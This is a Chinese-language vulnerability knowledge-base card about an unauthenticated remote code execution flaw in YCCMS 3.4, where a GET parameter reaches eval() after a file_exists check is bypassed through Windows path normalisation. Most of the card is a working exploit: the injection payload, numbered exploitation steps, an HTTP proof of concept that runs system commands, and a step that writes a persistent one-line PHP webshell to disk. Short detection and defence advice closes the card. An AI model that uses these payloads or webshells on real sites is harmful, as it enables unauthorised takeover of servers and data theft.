---
id: web-php-rce-yccms-factory-eval-file-exists-bypass
title: YCCMS 3.4 Factory.setAction eval 拼接 $a：file_exists 用 $a 拼路径可被 //../ 归一化绕过，/config/count.php?a=Factory();@eval(...);//../ 未授权 RCE
type: scenario
domain: web
path: web/php/rce
technique: yccms-factory-eval-file-exists-normalization-bypass
tags:
- php
- yccms
- cms
- code-execution
- eval
- file-exists-bypass
- rce
cve: []
severity: critical
confidence: high
affected_versions: YCCMS v3.4
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:16:15+08:00'
  notes: 已对照原文与截图核对：img10 Factory.class.php setAction 中 file_exists(ROOT_PATH.'controller/'.ucfirst($a).'Action.class.php') 与 eval('self::$_obj = new '.ucfirst($a).'Action();') 同源可控；img11 run.inc.php Factory::setAction()->run()；img12 /admin/index.php 与 /config/count.php 均 include run.inc.php；img13 AntSword 连入 C:/phpStudy/PHPtutorial/WWW/yccms/config/ 证明未授权 RCE 打通。已修正补充：该 file_exists 绕过依赖 Windows Win32 路径规范化先折叠 //../（原文环境 phpStudy/Windows；Linux 下中间目录需存在），staging 与 knowledge 同步。affected_versions 按原文 v3.4 源码包设置。判重：dedup 全 new/related，与其它 CMS 写文件/eval 链不同，dup-scan 无本卡 pair。未复现。
url: /docs/web/php/rce/web-php-rce-yccms-factory-eval-file-exists-bypass/
draft: false
kb_aliases:
- YCCMS 命令执行
- Factory.class.php eval
- file_exists 绕过
- count.php a 参数
- Factory();phpinfo();//../
- YCCMS getshell
---

## 一句话结论

YCCMS 3.4 的 `public/class/Factory.class.php` 把 `$_GET['a']` 经 `ucfirst()` 后同时拼进 `file_exists(ROOT_PATH.'controller/'.ucfirst($a).'Action.class.php')` 检查与 `eval('self::$_obj = new '.ucfirst($a).'Action();')` 执行；用 `a=Factory();@eval($_POST[v]);//../` 让 file_exists 路径经 `//../` 归一化回 `controller/Action.class.php`（真实存在）通过检查，而 eval 实际执行 `new Factory(); @eval($_POST[v]); //../Action();`，访问包含 `Factory::setAction()->run()` 的 `/config/count.php` 即可未授权执行任意 PHP/系统命令。

## 原理

- **漏洞代码**：`Factory::setAction()` 中 `$a = self::getA()`（即 `$_GET['a']`，默认 `login`）；若 `$a` 在 admin 名单内且无 `$_SESSION['admin']` 则跳登录；随后：
  - `if (!file_exists(ROOT_PATH.'controller/'.ucfirst($a).'Action.class.php')) $a = 'login';`
  - `eval('self::$_obj = new '.ucfirst($a).'Action();');`
- **检查与执行用同一可控串**：`$a` 直接参与路径拼接与 eval 字符串拼接，攻击者在 `$a` 中注入分号即可在 `new XxxAction()` 后追加任意语句。
- **file_exists 归一化绕过**：payload `Factory();@eval($_POST[v]);//../` 使检查路径变为 `.../controller/Factory();@eval($_POST[v]);//../Action.class.php`；Windows 的 Win32 路径规范化会先折叠 `..`（不要求中间目录存在），最终等价于 `.../controller/Action.class.php`——该文件真实存在（`controller/Action.class.php`），检查通过，`$a` 不被替换为 `login`。该绕过依赖 Windows 路径处理（原文环境 phpStudy/Apache on Windows）；Linux 下 `a/b/../c` 要求中间目录存在，通常无法直接复现。
- **eval 执行**：随后 eval 的内容为 `self::$_obj = new Factory();@eval($_POST[v]);//../Action();`；分号结束 `new Factory()` 赋值后执行 `@eval($_POST[v])`，`//../` 把尾部 `Action();` 注释掉，POST 参数 `v` 即任意 PHP 代码。
- **未授权入口**：`/config/count.php`（以及 `/admin/index.php`）包含 `config/run.inc.php`，后者执行 `Factory::setAction()->run()`；`count.php` 不需要后台会话，且 payload 不在 admin 名单内不会触发登录跳转，故未授权可用。
- **危害**：任意 PHP 代码执行（`@eval($_POST[v])`），可进一步 `system($_POST[c])` 或写文件/连 WebShell。

## 触发条件

- 目标为 YCCMS v3.4（原文标注），`public/class/Factory.class.php`、`controller/Action.class.php`、`config/run.inc.php` 存在。
- `/config/count.php` 或 `/admin/index.php` 可从攻击者网络访问。
- PHP 版本与操作系统对 `file_exists` 的 `..` 归一化行为符合原文环境（PHP 5.5.38 + Apache on Windows/phpStudy；Win32 路径规范化会先折叠 `..`）。
- 无需登录（payload 不在 admin 白名单，不进入登录跳转分支）。

## 利用步骤

1. 访问 `http://target/yccms/config/count.php` 确认包含 run.inc.php 且可访问。
2. 先验证代码执行：`config/count.php?a=Factory();phpinfo();//../`（或 `print` 标记）。
3. 使用一句话 payload 写/连 shell：
   `http://target/yccms/config/count.php?a=Factory();@eval($_POST[v]);//../`
   POST `v=system('whoami');`。
4. 也可直接 `@eval($_POST[v])` 中执行 `file_put_contents('shell.php','<?php @eval($_REQUEST[6]);?>')` 落盘持久化。
5. 用管理工具连接写入的木马或直接命令执行继续利用。

## PoC

```http
GET /yccms/config/count.php?a=Factory();@eval($_POST[v]);//../ HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

v=system('whoami');
```

原文实测：`config/count.php?a=Factory();@eval($_POST[v]);//../` 后，用一句话木马客户端（POST 参数 `v`）连接成功，获得网站 shell。

## 变体与关联

- `setModel()` 中同款 `eval('self::$_obj = new '.ucfirst($a).'Model();')` 也可尝试同样思路（需对应文件存在性配合）。
- file_exists 归一化绕过也适用于其他"检查路径与实际执行串相同"的代码：可用 `;`、`//`、`../`、大小写/空格等让检查路径指向真实文件而执行串被注入。
- 其他入口：`/admin/index.php` 同样 include run.inc.php；若有登录态则不触发跳转，直接利用更稳。

## 检测与防御

- 检测：请求 `a` 参数含 `;`、`(`、`)`、`//`、`../`、`eval`、`Factory` 等特征；`file_exists` 路径与 eval 字符串拼接的代码模式；异常 PHP 进程执行系统命令。
- 防御：不要用用户输入拼接 `eval`；类名/动作名使用严格白名单（`in_array($a, ['login','nav',...], true)` 且直接使用固定映射）；`file_exists` 校验后用映射表取类名而非原串；生产环境禁用/审计 `eval`；WAF 拦截参数中的 PHP 代码特征。
